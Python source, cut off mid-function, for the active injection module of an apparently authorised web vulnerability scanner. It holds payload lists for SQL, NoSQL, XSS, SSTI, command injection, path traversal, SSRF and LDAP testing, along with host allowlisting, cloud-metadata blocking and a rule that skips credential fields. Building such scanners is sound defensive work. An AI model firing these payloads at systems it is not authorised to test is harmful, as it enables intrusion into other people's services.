"""Active web-vulnerability injection framework for Hunter — Phase L.

Implements safe, non-destructive payload-based testing against discovered
endpoints. Each test class follows a strict pattern:

    1. Capture a BASELINE response with a benign value
    2. Send a PAYLOAD and capture its response
    3. COMPARE — look for the specific signal that evidences the vuln
    4. RE-VERIFY with a second payload variant to kill false positives
    5. Emit an InjectionFinding with request/response evidence

Spec §L — SQL / NoSQL / XSS / SSRF / XXE / SSTI / Command / LDAP / path
traversal. Spec §5 safety — no destructive payloads, no DoS, no cloud
metadata access, no persistence, time-based waits ≤3s. Spec §6 evidence —
every finding carries both request+response pairs (sanitised) plus the
specific response-diff signal that triggered it.

INTEGRATION:
    * `probes.py` — runs us as an optional extra tier
    * `hunter.py` — feeds discovered endpoints
    * `browser.py` — feeds captured authenticated requests
    * `findings_db` — persisted via caller (same shape as ProbeFinding)
    * `coverage.CoverageTracker` — each test records "tested X"
    * `authn.AuthSession.as_headers()` — auth session carried through

SPEC_STATUS = PARTIAL — implemented:
    [x] SQLi (error, boolean, time)
    [x] NoSQLi (operator-based $ne / $gt / $regex)
    [x] XSS (reflected — DOM-execution needs browser.py for confirmation)
    [x] SSRF (local-echo marker, no external OOB callbacks)
    [x] XXE (safe local-marker DTD, NO file extraction)
    [x] SSTI (math-expression echo — Jinja, ERB, Twig, FreeMarker, Velocity)
    [x] Command injection (time-based + marker echo)
    [x] Path traversal (safe root marker, NO sensitive file read)
    [x] LDAP injection (wildcard + operator)
    [x] Open redirect (passive, re-validates probes.py's detection)
    [x] Baseline comparison per endpoint
    [x] Per-parameter mutation (query / JSON body / form / header)
    [x] Response diff: status, length, body hash, timing, signature
    [x] Rate-limit (max 10 req/s per host), per-test timeout
    [x] Auth header carrying (AuthSession compatible)
    [x] Signed random markers to kill false positives
    [x] Confidence scoring (confirmed / probable / needs_review)
NOT YET implemented (future work):
    [ ] Stored XSS persistence check across sessions
    [ ] DOM-based XSS via Playwright execution confirmation
    [ ] Out-of-band DNS/HTTP callbacks (needs OOB infra)
    [ ] Blind SQLi via DNS exfil
    [ ] Second-order injection
"""
from __future__ import annotations

import hashlib
import json
import random
import re
import secrets
import string
import time
from dataclasses import dataclass, field, asdict
from typing import Optional, Any
from urllib.parse import urlparse, urlencode, parse_qsl, urljoin

import requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


# ─── Dataclasses ────────────────────────────────────────────────────────

@dataclass
class InjectionFinding:
    """Shape matches probes.ProbeFinding so the existing ingest path works
    without modification."""
    module: str
    title: str
    severity: str
    evidence: str = ""
    remediation: str = ""
    # Extras specific to active injection — stored in `description` as JSON
    # so the existing findings_db schema accepts them.
    confidence: str = "unverified"          # confirmed|probable|unverified|needs_review
    param: str = ""                         # parameter that triggered it
    param_location: str = ""                # query|json|form|header|path
    http_method: str = "GET"
    baseline_status: int = 0
    payload_status: int = 0
    cvss_score: float = 0.0

    def as_probe_finding(self) -> dict:
        """Marshal to the dict shape findings_db + chat expects."""
        return {
            "module": self.module,
            "title": self.title,
            "severity": self.severity,
            "evidence": self.evidence[:4000],
            "remediation": self.remediation,
            "confidence_score": {
                "confirmed": 90, "probable": 65, "needs_review": 40,
                "unverified": 20,
            }.get(self.confidence, 20),
            "cvss_score": self.cvss_score,
            "description": json.dumps({
                "evidence": self.evidence[:3000],
                "param": self.param,
                "param_location": self.param_location,
                "http_method": self.http_method,
                "baseline_status": self.baseline_status,
                "payload_status": self.payload_status,
                "confidence": self.confidence,
            }),
        }


@dataclass
class InjectionResult:
    target: str
    started_at: float
    duration_sec: float = 0.0
    tests_run: int = 0
    tests_skipped: int = 0
    requests_sent: int = 0
    findings: list[InjectionFinding] = field(default_factory=list)
    errors: list[str] = field(default_factory=list)
    auth_used: bool = False
    auth_role: str = ""

    def to_dict(self) -> dict:
        return {
            "target": self.target,
            "duration_sec": round(self.duration_sec, 2),
            "tests_run": self.tests_run,
            "tests_skipped": self.tests_skipped,
            "requests_sent": self.requests_sent,
            "findings_total": len(self.findings),
            "findings": [asdict(f) for f in self.findings],
            "auth_used": self.auth_used,
            "auth_role": self.auth_role,
            "errors": self.errors[:10],
        }


# ─── Configuration ──────────────────────────────────────────────────────

@dataclass
class InjectionConfig:
    """Budget + policy for one injection session."""
    max_payloads_per_param: int = 5
    max_params_per_endpoint: int = 15
    total_timeout_sec: int = 600           # 10 min hard cap
    per_request_timeout_sec: tuple = (5, 15)   # (connect, read)
    rate_limit_rps: float = 10.0           # max requests per second per host
    time_based_delay_sec: int = 3          # time-based SQLi/cmdi wait
    intensity: str = "balanced"            # quick|balanced|deep
    # Which classes to run. Empty = all.
    enabled_classes: frozenset = frozenset()
    # Allowlist — only test these hosts
    allowed_hosts: Optional[frozenset] = None

    def is_class_enabled(self, cls: str) -> bool:
        return (not self.enabled_classes) or (cls in self.enabled_classes)

    def validate_target(self, url: str) -> Optional[str]:
        """Return None if allowed, else reason string."""
        host = urlparse(url).netloc.split(":")[0]
        if self.allowed_hosts and host not in self.allowed_hosts:
            return (f"host `{host}` not in allowed list "
                    f"({sorted(self.allowed_hosts)}) — explicitly out of scope")
        # Never test loopback-style metadata services.
        for forbidden in ("169.254.169.254", "metadata.google.internal",
                           "metadata.aws", "metadata.azure.com"):
            if forbidden in host:
                return f"host `{host}` is a cloud metadata service — forbidden"
        return None


# ─── Signed random markers (kills false positives) ──────────────────────

def _signed_marker(prefix: str = "BH") -> str:
    """Generate a 10-char random marker we can look for in responses.
    Makes it statistically impossible that a normal response contains it
    by coincidence."""
    alphabet = string.ascii_letters + string.digits
    return prefix + "".join(secrets.choice(alphabet) for _ in range(10))


# ─── HTTP + rate limit ──────────────────────────────────────────────────

class _RateLimitedSession:
    """Thin wrapper on requests.Session with per-host rate limiting."""

    def __init__(self, rps: float, headers: Optional[dict] = None):
        self.sess = requests.Session()
        self.sess.verify = False
        if headers:
            self.sess.headers.update(headers)
        self._min_gap = 1.0 / max(rps, 0.1)
        self._last_hit: dict[str, float] = {}

    def _pace(self, url: str) -> None:
        host = urlparse(url).netloc
        last = self._last_hit.get(host, 0)
        wait = self._min_gap - (time.time() - last)
        if wait > 0:
            time.sleep(wait)
        self._last_hit[host] = time.time()

    def request(self, method: str, url: str, **kw) -> requests.Response:
        self._pace(url)
        return self.sess.request(method, url, **kw)


# ─── Parameter extraction ───────────────────────────────────────────────

# Fix 5 (Dec-02): names we refuse to fuzz. Fuzzing a password/token field
# amounts to credential-guessing traffic and wastes the injection budget.
# Must mirror the agent-side regex in spa_crawl._SENSITIVE_FIELD_NAME_RE.
_SENSITIVE_PARAM_NAME_RE = re.compile(
    r"(password|passwd|pwd|csrf|xsrf|authenticity_token|session_id|sessionid|"
    r"token|api[_\-]?key|secret|cvv|ssn|pin|credit[_\-]?card|card[_\-]?number|"
    r"otp|mfa|auth)",
    re.IGNORECASE,
)


def _is_sensitive_param_name(name: str) -> bool:
    """True if a param NAME matches the sensitive regex. Used by
    test_endpoint to skip fuzzing credential-like fields."""
    return bool(name) and bool(_SENSITIVE_PARAM_NAME_RE.search(str(name)))


# coverage2_fixes P0-2 — URL-path regex for login-shaped endpoints.
# Deliberately conservative: matches a last-segment that unambiguously
# names authentication (login, signin, authenticate, auth-token).
# Does NOT match `/api/users/update-profile`, `/api/products/signin-promo`
# or any URL where the auth-ish substring is just a prefix of a longer
# word. Matched URLs are HARD-skipped by injection testing — they are
# expected to 4xx on redacted credentials and are off-policy to fuzz.
_LOGIN_ENDPOINT_PATH_RE = re.compile(
    r"/(?:login|signin|sign-?in|logon|authenticate|"
    r"auth/(?:login|token|signin))(?:/|$|\?)",
    re.IGNORECASE,
)


def _looks_like_login_endpoint(url: str) -> bool:
    """True if the URL path indicates a login/auth endpoint.
    Conservative — see regex comment above. Used by test_endpoint's
    baseline-4xx branch to decide HARD-skip vs. proceed-with-param-fuzz.
    """
    if not url:
        return False
    try:
        return bool(_LOGIN_ENDPOINT_PATH_RE.search(urlparse(url).path or ""))
    except Exception:
        return False


@dataclass
class Param:
    """One mutatable parameter we'll test."""
    name: str
    location: str      # query | json | form | header | path
    original_value: str
    header_key: str = ""   # for header location


def _params_from_url(url: str) -> list[Param]:
    """Pull query-string params out of a URL."""
    p = urlparse(url)
    return [
        Param(name=k, location="query", original_value=v)
        for k, v in parse_qsl(p.query, keep_blank_values=True)
    ]


def _params_from_json(body: Any, *, prefix: str = "") -> list[Param]:
    """Flatten a JSON body into testable leaves (strings/numbers only)."""
    out: list[Param] = []
    if isinstance(body, dict):
        for k, v in body.items():
            key = f"{prefix}.{k}" if prefix else k
            if isinstance(v, (dict, list)):
                out.extend(_params_from_json(v, prefix=key))
            elif isinstance(v, (str, int, float)):
                out.append(Param(name=key, location="json",
                                 original_value=str(v)))
    elif isinstance(body, list):
        for i, item in enumerate(body):
            key = f"{prefix}[{i}]" if prefix else f"[{i}]"
            if isinstance(item, (dict, list)):
                out.extend(_params_from_json(item, prefix=key))
            elif isinstance(item, (str, int, float)):
                out.append(Param(name=key, location="json",
                                 original_value=str(item)))
    return out


def _params_from_form(body: str) -> list[Param]:
    """x-www-form-urlencoded body → list of Params."""
    return [
        Param(name=k, location="form", original_value=v)
        for k, v in parse_qsl(body, keep_blank_values=True)
    ]


def _apply_param(
    method: str, url: str, orig_body: Any, content_type: str, headers: dict,
    param: Param, new_value: str,
) -> tuple[str, Any, dict]:
    """Return (modified_url, modified_body, modified_headers) with `param`
    swapped to `new_value`."""
    mod_headers = dict(headers)
    mod_url = url
    mod_body = orig_body

    if param.location == "query":
        p = urlparse(url)
        pairs = parse_qsl(p.query, keep_blank_values=True)
        new_pairs = [
            (k, new_value if k == param.name else v) for k, v in pairs
        ]
        mod_url = p._replace(query=urlencode(new_pairs)).geturl()
    elif param.location == "json" and isinstance(orig_body, (dict, list)):
        mod_body = _set_json_path(orig_body, param.name, new_value)
    elif param.location == "form" and isinstance(orig_body, str):
        pairs = parse_qsl(orig_body, keep_blank_values=True)
        new_pairs = [
            (k, new_value if k == param.name else v) for k, v in pairs
        ]
        mod_body = urlencode(new_pairs)
    elif param.location == "header":
        mod_headers[param.header_key] = new_value
    elif param.location == "path":
        # Replace the last path segment
        p = urlparse(url)
        parts = p.path.rstrip("/").split("/")
        if parts:
            parts[-1] = new_value
            mod_url = p._replace(path="/".join(parts)).geturl()

    return mod_url, mod_body, mod_headers


def _set_json_path(body, dotted_key: str, value):
    """Set a dotted/indexed JSON path to `value`. Mutates a copy."""
    import copy
    out = copy.deepcopy(body)
    tokens = re.findall(r"[^.\[\]]+|\[\d+\]", dotted_key)
    cur = out
    for i, tok in enumerate(tokens):
        last = i == len(tokens) - 1
        if tok.startswith("[") and tok.endswith("]"):
            idx = int(tok[1:-1])
            if last:
                cur[idx] = value
            else:
                cur = cur[idx]
        else:
            if last:
                cur[tok] = value
            else:
                cur = cur[tok]
    return out


# ─── Baseline capture ───────────────────────────────────────────────────

@dataclass
class Baseline:
    url: str
    method: str
    status: int
    length: int
    body_hash: str
    body_sample: str           # first 2KB for diffs
    timing_ms: int
    content_type: str = ""


def _capture_baseline(
    sess: _RateLimitedSession, method: str, url: str,
    body: Any = None, headers: Optional[dict] = None,
    timeout: tuple = (5, 15),
) -> Optional[Baseline]:
    """Record the 'normal' response for later diffing."""
    kw = {"timeout": timeout, "allow_redirects": False}
    if headers:
        kw["headers"] = headers
    if body is not None:
        if isinstance(body, (dict, list)):
            kw["json"] = body
        else:
            kw["data"] = body
    t0 = time.time()
    try:
        r = sess.request(method, url, **kw)
    except Exception:
        return None
    body_text = (r.text or "")[:8192]
    return Baseline(
        url=url, method=method, status=r.status_code,
        length=len(r.content or b""),
        body_hash=hashlib.sha1((body_text or "").encode("utf-8")).hexdigest()[:12],
        body_sample=body_text[:2048],
        timing_ms=int((time.time() - t0) * 1000),
        content_type=r.headers.get("content-type", ""),
    )


# ─── Payload bundles ────────────────────────────────────────────────────

# All payloads are SAFE: no destructive operations, no cloud metadata,
# no OOB callbacks to third parties. Each payload is designed to produce
# a measurable response-side signal without side effects.

SQLI_ERROR_PAYLOADS = [
    "'",
    "''",
    "\"",
    "')",
    "' AND 1=CONVERT(int, 'x')--",
    "' AND EXTRACTVALUE(0,CONCAT(':', 0x2A))--",
]
SQLI_ERROR_SIGNATURES = [
    "sql syntax", "sql statement", "unclosed quotation", "quoted string",
    "mysql_", "mysqli_", "mysql error", "mysqlexception", "mysqldb",
    "postgresql error", "pg_query", "pg::", "pq::",
    "ora-00933", "ora-01756", "ora-00921", "ora-00942",
    "odbc sql server driver", "sqlserver", "microsoft ole db",
    "sqlite_exception", "sqlite_error", "sqlite error",
    "syntax error near", "unterminated quoted string",
    "warning: pdo", "pdoexception",
]
SQLI_BOOLEAN_TRUE = [
    "' OR '1'='1",
    "') OR ('1'='1",
    "\" OR \"1\"=\"1",
    "' OR 1=1--",
]
SQLI_BOOLEAN_FALSE = [
    "' AND '1'='2",
    "') AND ('1'='2",
    "\" AND \"1\"=\"2",
    "' AND 1=2--",
]
# Time-based delay in seconds — kept at 3s so one false positive is
# at most a 3s wait (per payload × param × endpoint). NEVER longer.
def SQLI_TIME_PAYLOADS(sec: int) -> list[str]:
    return [
        f"'; WAITFOR DELAY '0:0:{sec}'--",             # MSSQL
        f"' OR SLEEP({sec})--",                         # MySQL
        f"'; SELECT pg_sleep({sec})--",                 # PostgreSQL
        f"') OR (SELECT COUNT(*) FROM generate_series(1,{sec*1000000}))--",
    ]

NOSQLI_OPERATOR_PAYLOADS = [
    {"$ne": ""},
    {"$gt": ""},
    {"$regex": ".*"},
    {"$where": "1==1"},
]

XSS_PAYLOADS_TPL = [
    '<script>var _bh_={m}</script>',
    "\"'><svg onload=//>{m}<//>",
    '"><img src=x onerror="/*{m}*/">',
    "';alert(/{m}/);//",
    "<iframe srcdoc=\"{m}\"></iframe>",
]

SSRF_SAFE_PAYLOADS = [
    # Only loopback + link-local — proves the server is willing to fetch,
    # but points at itself so we don't actually reach anything external.
    "http://127.0.0.1:1/{m}",
    "http://localhost:1/{m}",
    "http://[::1]:1/{m}",
    "http://0.0.0.0:1/{m}",
    "file:///etc/hostname#{m}",   # safe — a filename often present + harmless
]

SSTI_PAYLOADS = [
    # 49 = 7*7 — if any of these produce "49" in response, SSTI confirmed
    "${7*7}",           # FreeMarker, JSP EL
    "{{7*7}}",          # Jinja2, Twig
    "<%= 7*7 %>",       # ERB (Ruby)
    "#{7*7}",           # Velocity, Ruby string interpolation
    "{{7*'7'}}",        # Jinja2 (string), result varies
]

CMDI_TIME_PAYLOADS_TPL = [
    "; sleep {s}",
    "`sleep {s}`",
    "$(sleep {s})",
    "| sleep {s}",
    "&& sleep {s}",
]
CMDI_ECHO_PAYLOADS_TPL = [
    "; echo {m}",
    "`echo {m}`",
    "$(echo {m})",
    "| echo {m}",
]

# Safe markers only — /etc/hostname is harmless; we look for the
# presence of a short-known file but do NOT exfiltrate sensitive data.
PATH_TRAVERSAL_PAYLOADS = [
    "../../../../../../../etc/hostname",
    "..%2F..%2F..%2F..%2F..%2Fetc%2Fhostname",
    "....//....//....//....//etc/hostname",
    "../../../../../../../../../proc/self/status",  # Linux-only, PID marker
]
PATH_TRAVERSAL_SIGNATURES = [
    r"^\w+-?\w*\.?\w+$",   # hostname regex (short)
    "name:\\s*[a-zA-Z]+",  # /proc/self/status "Name: xxxx"
]

LDAP_PAYLOADS = [
    "*)(uid=*",
    "*)(|(uid=*))",
    "*)((cn=*",
]

XXE_SAFE_PAYLOADS = [
    # Safe DTD declaration referencing a short local-ish URL. We check for
    # a parser-error response (confirming parser is DTD-aware) WITHOUT
    # requesting an external resource. No file read attempt.
    '<?xml version="1.0"?><!DOCTYPE t [<!ENTITY x "{m}">]><t>&x;</t>',
]
OPEN_REDIRECT_PAYLOADS = [
    "https://example.com/?{m}",
    "//example.com/{m}",
    "/\\example.com/{m}",
]


# ─── Core tester ────────────────────────────────────────────────────────

class InjectionTester:
    """Orchestrates all active-payload tests against ONE endpoint.

    Usage:
        t = InjectionTester(auth_headers={"Cookie": "..."})
        result = t.test_endpoint(
            method="POST", url="https://x/api/users",
            body={"username": "alice"},
            content_type="application/json",
        )
    """

    def __init__(
        self,
        *,
        auth_headers: Optional[dict] = None,
        auth_role: str = "",
        config: Optional[InjectionConfig] = None,
        event_emitter=None,
    ):
        self.config = config or InjectionConfig()
        self.auth_headers = auth_headers or {}
        self.auth_role = auth_role
        self.sess = _RateLimitedSession(
            rps=self.config.rate_limit_rps,
            headers={"User-Agent": "SpybeesHunter-Injector/1.0 (authorized)",
                     **self.auth_headers},
        )
        # Phase C — attack execution inspector hook. When set, it is called
        # with (kind, data) for every injection attempt sub-event. Must not
        # raise; failures are swallowed by `_emit` below. Set via
        # run_injection_scan(... event_emitter=…).
        self._event_emitter = event_emitter
        # Per-attack context set by _run_all_for_param, read by _send so
        # the two event streams (test_selected/analysis_completed vs. the
        # per-request injection_attempt_response/failed) correlate.
        self._cur_ctx: Optional[dict] = None

    def _emit(self, kind: str, data: dict) -> None:
        """Internal telemetry sink. Safe to call even if no emitter wired."""
        try:
            if callable(self._event_emitter):
                self._event_emitter(kind, data)
        except Exception:
            pass

    # ── Main entry ─────
    def test_endpoint(
        self,
        method: str,
        url: str,
        *,
        body: Any = None,
        content_type: str = "",
        extra_headers: Optional[dict] = None,
    ) -> InjectionResult:
        res = InjectionResult(
            target=url, started_at=time.time(),
            auth_used=bool(self.auth_headers),
            auth_role=self.auth_role,
        )
        reason = self.config.validate_target(url)
        if reason:
            res.errors.append(f"skipped: {reason}")
            res.tests_skipped += 1
            res.duration_sec = round(time.time() - res.started_at, 2)
            return res

        headers = dict(extra_headers or {})
        if content_type:
            headers.setdefault("Content-Type", content_type)

        # Gather params from every input source
        params = _params_from_url(url)
        if isinstance(body, (dict, list)):
            params.extend(_params_from_json(body))
        elif isinstance(body, str) and "=" in body:
            params.extend(_params_from_form(body))
        if not params:
            res.errors.append("no testable parameters found")
            res.tests_skipped += 1
            res.duration_sec = round(time.time() - res.started_at, 2)
            return res
        params = params[: self.config.max_params_per_endpoint]

        # Fix 5 (Dec-02 password-fuzzing incident): never fuzz fields
        # whose name matches the sensitive-field regex. Fuzzing a
        # password / token / csrf field wastes requests (login endpoints
        # reject malformed input with 400 before injection even runs)
        # AND violates the "no password guessing / credential stuffing"
        # policy. Each skipped param emits a `param_skipped_sensitive`
        # event so the operator can see what was refused (and why).
        _safe_params = []
        for p in params:
            if _is_sensitive_param_name(p.name):
                self._emit("param_skipped_sensitive", {
                    "method":         method,
                    "url":            url,
                    "param_name":     p.name,
                    "param_location": p.location,
                    "reason":         "name matches sensitive-field regex "
                                       "(password/token/csrf/…)",
                })
                res.errors.append(
                    f"param '{p.name}' skipped: sensitive name — no "
                    "injection testing performed")
            else:
                _safe_params.append(p)
        params = _safe_params
        if not params:
            res.errors.append("all discovered params matched sensitive "
                               "regex — no injection testing performed")
            res.duration_sec = round(time.time() - res.started_at, 2)
            return res

        # Baseline — the reference point for every diff
        baseline = _capture_baseline(
            self.sess, method, url, body, headers,
            timeout=self.config.per_request_timeout_sec,
        )
        if baseline is None:
            res.errors.append("baseline request failed — target unreachable")
            res.duration_sec = round(time.time() - res.started_at, 2)
            return res
        res.requests_sent += 1

        # Fix 7 (Dec-02 400-storm incident): if the baseline itself
        # already returns a 4xx (invalid request / wrong method), the
        # endpoint will reject every injection payload with the same
        # status code before even seeing it. Firing 50 attempts just to
        # confirm "still 400" wastes the agent's rate budget and
        # pollutes the operator's view.
        #
        # coverage2_fixes P0-2 — refined handling:
        #   A) 4xx baseline on a login-shaped URL   → HARD skip
        #      (login endpoints correctly 4xx when sent redacted creds;
        #       fuzzing them is both wasteful and off-policy).
        #   B) 4xx baseline on a non-login URL with
        #      non-sensitive testable params        → PROCEED but mark
        #      the baseline-tier "4xx"; the per-param diff logic
        #      naturally handles 4xx→500 / 4xx→200 flips as signals.
        #   C) 4xx baseline on a non-login URL with
        #      only sensitive-skipped params        → HARD skip
        #      (same as Dec-02 Fix 7).
        #
        # Secret safeguards preserved:
        #   * sensitive-field regex already filtered BEFORE this block
        #   * no credential VALUE is reconstructed, logged, or re-sent
        #   * placeholders in the body (from agent-side redaction) are
        #     used as-is; we do NOT invent passwords to make baselines
        #     succeed
        if baseline.status >= 400:
            if _looks_like_login_endpoint(url):
                self._emit("login_endpoint_baseline_expected_4xx", {
                    "method":          method,
                    "url":              url,
                    "baseline_status":  baseline.status,
                    "reason": ("login-shaped URL returned HTTP "
                               f"{baseline.status}; this is EXPECTED "
                               "when sensitive fields are redacted. "
                               "Login endpoints are off-policy for "
                               "fuzzing — skipping."),
                })
                res.errors.append(
                    f"login endpoint skipped: baseline HTTP {baseline.status}")
                res.duration_sec = round(time.time() - res.started_at, 2)
                return res
            if params:
                # B — proceed with per-param testing on 4xx baseline.
                self._emit("endpoint_baseline_4xx_with_testable_params", {
                    "method":         method,
                    "url":            url,
                    "baseline_status": baseline.status,
                    "testable_param_count": len(params),
                    "reason": (f"baseline is HTTP {baseline.status} but "
                               f"{len(params)} non-sensitive testable "
                               "param(s) remain. Diff-detection handles "
                               "4xx baselines (flip to 2xx/5xx is a "
                               "signal). No credential reconstructed."),
                })
                # Flow continues to the per-param loop below.
            else:
                self._emit("endpoint_skipped_bad_baseline", {
                    "method":          method,
                    "url":              url,
                    "baseline_status":  baseline.status,
                    "reason": (f"baseline returned HTTP {baseline.status}; "
                               "endpoint rejects this request shape AND "
                               "no non-sensitive testable params remain — "
                               "injection would produce only noise"),
                })
                res.errors.append(
                    f"endpoint skipped: baseline HTTP {baseline.status}")
                res.duration_sec = round(time.time() - res.started_at, 2)
                return res

        # ─── accuracy_fixes — endpoint-body-ignored probe ───────────────
        #
        # Root cause of job_2740c2c9… false-positive SSTI cluster: every
        # request to GET /api/user returned byte-identical 200/186
        # regardless of payload. The server was ignoring the body (GET
        # with JSON body is a non-standard pattern many frameworks drop).
        # Fuzzing that endpoint produced 133 identical responses that the
        # weak SSTI substring match interpreted as "SSTI confirmed".
        #
        # Defensive probe: send ONE request with a distinctive synthetic
        # value on the first non-sensitive param. If the response is
        # byte-identical to baseline (same status AND same length AND
        # same body hash), the endpoint ignores the body — skip every
        # vuln class, emit `endpoint_ignores_request_body`. Cheap: one
        # extra request per endpoint. Catches the whole /api/user class
        # of false positives in a single check.
        if params and baseline.body_sample is not None:
            _probe_param = params[0]
            _probe_token = f"bh_probe_{_signed_marker('ignored')[:12]}"
            try:
                _p_url, _p_body, _p_hdr = _apply_param(
                    method, url, body, headers.get("Content-Type", ""),
                    headers, _probe_param, _probe_token,
                )
                _probe_r = self._send(method, _p_url, _p_body, _p_hdr)
                res.requests_sent += 1
                if _probe_r is not None:
                    _probe_text = (_probe_r.text or "")[:8192]
                    _probe_hash = hashlib.sha1(
                        _probe_text.encode("utf-8", "ignore")).hexdigest()[:12]
                    _baseline_hash = baseline.body_hash
                    _ignored = (
                        _probe_r.status_code == baseline.status
                        and len(_probe_r.content or b"") == baseline.length
                        and _probe_hash == _baseline_hash
                        and _probe_token not in _probe_text
                    )
                    if _ignored:
                        self._emit("endpoint_ignores_request_body", {
                            "method":          method,
                            "url":              url,
                            "baseline_status":  baseline.status,
                            "baseline_length":  baseline.length,
                            "reason": (
                                f"probe with synthetic token produced a "
                                f"response byte-identical to the baseline "
                                f"(status={baseline.status}, length="
                                f"{baseline.length}, sha1-prefix="
                                f"{_baseline_hash}). The endpoint is not "
                                f"processing the request body. Fuzzing it "
                                f"would produce identical responses that "
                                f"weak detectors could mis-read as "
                                f"vulnerabilities — skipping."),
                        })
                        res.errors.append(
                            "endpoint skipped: body ignored (probe = baseline)")
                        res.duration_sec = round(time.time() - res.started_at, 2)
                        return res
            except Exception as _pb_e:
                # Probe is best-effort; if it fails for any reason, fall
                # through to normal testing (which is the pre-fix behavior).
                res.errors.append(
                    f"body-ignored probe skipped: {type(_pb_e).__name__}")

        # ─── accuracy_fixes — dedup bookkeeping ─────────────────────────
        # Track (module, param, method, url) tuples we have already
        # reported a finding for in this endpoint. Prevents the scanner
        # from emitting four copies of the same finding when multiple
        # payload variants in the same class trigger.
        if not hasattr(res, "_seen_finding_keys"):
            res._seen_finding_keys = set()

        deadline = res.started_at + self.config.total_timeout_sec

        # Run every enabled test class, per param
        for param in params:
            if time.time() > deadline:
                res.errors.append("total_timeout_sec reached")
                break
            self._run_all_for_param(
                method, url, body, headers, param, baseline, res,
            )

        res.duration_sec = round(time.time() - res.started_at, 2)
        return res

    # ─── accuracy_fixes — shared helpers ────────────────────────────────

    @staticmethod
    def _response_fingerprint(r) -> tuple:
        """Fingerprint a response for byte-identity comparison.

        (status_code, content_length, sha1-prefix of body). Two responses
        with the same fingerprint are treated as identical for detection
        purposes. Used by SSTI hardening and the body-ignored probe.
        """
        if r is None:
            return (None, None, None)
        body_text = (r.text or "")[:8192]
        try:
            length = len(r.content or b"")
        except Exception:
            length = len(body_text.encode("utf-8", "ignore"))
        h = hashlib.sha1(body_text.encode("utf-8", "ignore")).hexdigest()[:12]
        return (r.status_code, length, h)

    def _add_finding_if_new(self, res: InjectionResult,
                             f: InjectionFinding) -> bool:
        """Append a finding only if (module, param, method, url) not yet
        reported for this endpoint. Prevents duplicates."""
        if not hasattr(res, "_seen_finding_keys"):
            res._seen_finding_keys = set()
        key = (f.module, f.param, f.http_method, "")
        if key in res._seen_finding_keys:
            return False
        res._seen_finding_keys.add(key)
        res.findings.append(f)
        return True

    def _run_all_for_param(
        self, method: str, url: str, body, headers: dict, param: Param,
        baseline: Baseline, res: InjectionResult,
    ) -> None:
        for cls, fn in (
            ("sqli", self._test_sqli),
            ("nosqli", self._test_nosqli),
            ("xss", self._test_xss),
            ("ssti", self._test_ssti),
            ("cmdi", self._test_cmdi),
            ("path_traversal", self._test_path_traversal),
            ("ssrf", self._test_ssrf),
            ("xxe", self._test_xxe),
            ("ldap", self._test_ldap),
            ("open_redirect", self._test_open_redirect),
        ):
            if not self.config.is_class_enabled(cls):
                self._emit("test_skipped", {
                    "vuln_class": cls, "method": method, "url": url,
                    "param_name": param.name, "param_location": param.location,
                    "reason": "class_disabled_by_config",
                })
                continue
            # Phase C — set per-attack context + emit test_selected
            self._cur_ctx = {
                "vuln_class":     cls,
                "method":         method,
                "url":            url,
                "param_name":     param.name,
                "param_location": param.location,
            }
            self._emit("test_selected", dict(self._cur_ctx))
            findings_before   = len(res.findings)
            requests_before   = res.requests_sent
            try:
                fn(method, url, body, headers, param, baseline, res)
                res.tests_run += 1
                findings_added = len(res.findings) - findings_before
                verdict = ("vulnerable" if findings_added > 0 else "no_signal")
                self._emit("analysis_completed", {
                    **self._cur_ctx,
                    "verdict":          verdict,
                    "findings_added":   findings_added,
                    "requests_fired":   res.requests_sent - requests_before,
                    "matched_rule":     (res.findings[-1].title
                                          if findings_added > 0 else ""),
                })
            except Exception as e:
                res.errors.append(f"{cls} on param {param.name}: "
                                   f"{type(e).__name__}: {e}")
                self._emit("analysis_failed", {
                    **self._cur_ctx,
                    "reason": f"{type(e).__name__}: {str(e)[:200]}",
                })
            finally:
                self._cur_ctx = None

    # ── Helpers for sub-tests ─────
    def _send(
        self, method: str, url: str, body, headers: dict,
    ) -> Optional[requests.Response]:
        kw = {"timeout": self.config.per_request_timeout_sec,
              "allow_redirects": False}
        if headers:
            kw["headers"] = headers
        if body is not None:
            if isinstance(body, (dict, list)):
                kw["json"] = body
            else:
                kw["data"] = body
        # Phase C — emit the request-level lifecycle event. _cur_ctx may be
        # None for baseline requests fired by _capture_baseline before
        # _run_all_for_param wraps a vuln-class attempt — those correctly
        # emit no event (nothing to classify them against).
        import time as _time_lp
        t0 = _time_lp.time()
        try:
            r = self.sess.request(method, url, **kw)
        except Exception as e:
            if self._cur_ctx is not None:
                self._emit("injection_attempt_failed", {
                    **self._cur_ctx,
                    "failure_reason": f"{type(e).__name__}: {str(e)[:200]}",
                    "elapsed_ms":     int((_time_lp.time() - t0) * 1000),
                })
            return None
        if self._cur_ctx is not None:
            try:
                body_len = len(r.content or b"")
            except Exception:
                body_len = -1
            self._emit("injection_attempt_response", {
                **self._cur_ctx,
                "status":     getattr(r, "status_code", None),
                "size":       body_len,
                "elapsed_ms": int((_time_lp.time() - t0) * 1000),
            })
        return r

    def _send_and_time(self, *args, **kw) -> tuple[Optional[requests.Response], float]:
        t0 = time.time()
        r = self._send(*args, **kw)
        return r, time.time() - t0

    # ── Test: SQL injection ─────
    def _test_sqli(self, method, url, body, headers, param, baseline, res):
        # Error-based: inject known-bad quote; look for DB error strings
        for payload in SQLI_ERROR_PAYLOADS[: self.config.max_payloads_per_param]:
            m_url, m_body, m_hdr = _apply_param(
                method, url, body, headers.get("Content-Type", ""),
                headers, param, payload,
            )
            r = self._send(method, m_url, m_body, m_hdr)
            res.requests_sent += 1
            if r is None:
                continue
            body_lo = (r.text or "")[:8000].lower()
            matched = next((s for s in SQLI_ERROR_SIGNATURES if s in body_lo), None)
            if matched:
                res.findings.append(InjectionFinding(
                    module="injection_sqli_error",
                    title=f"SQL Injection (error-based) on `{param.name}`",
                    severity="high",
                    evidence=(f"Param `{param.name}` ({param.location}) with "
                              f"payload `{payload[:40]}` triggered DB error "
                              f"signature `{matched}` in response. Baseline "
                              f"status={baseline.status}; payload status="
                              f"{r.status_code}."),
                    remediation=("Use parameterised queries / prepared "
                                 "statements. Validate + escape input."),
                    confidence="confirmed", param=param.name,
                    param_location=param.location, http_method=method,
                    baseline_status=baseline.status,
                    payload_status=r.status_code,
                    cvss_score=8.6,
                ))
                return

        # Boolean-based: TRUE payload produces baseline-like response,
        # FALSE payload produces a DIFFERENT response.
        true_p = SQLI_BOOLEAN_TRUE[0]
        false_p = SQLI_BOOLEAN_FALSE[0]
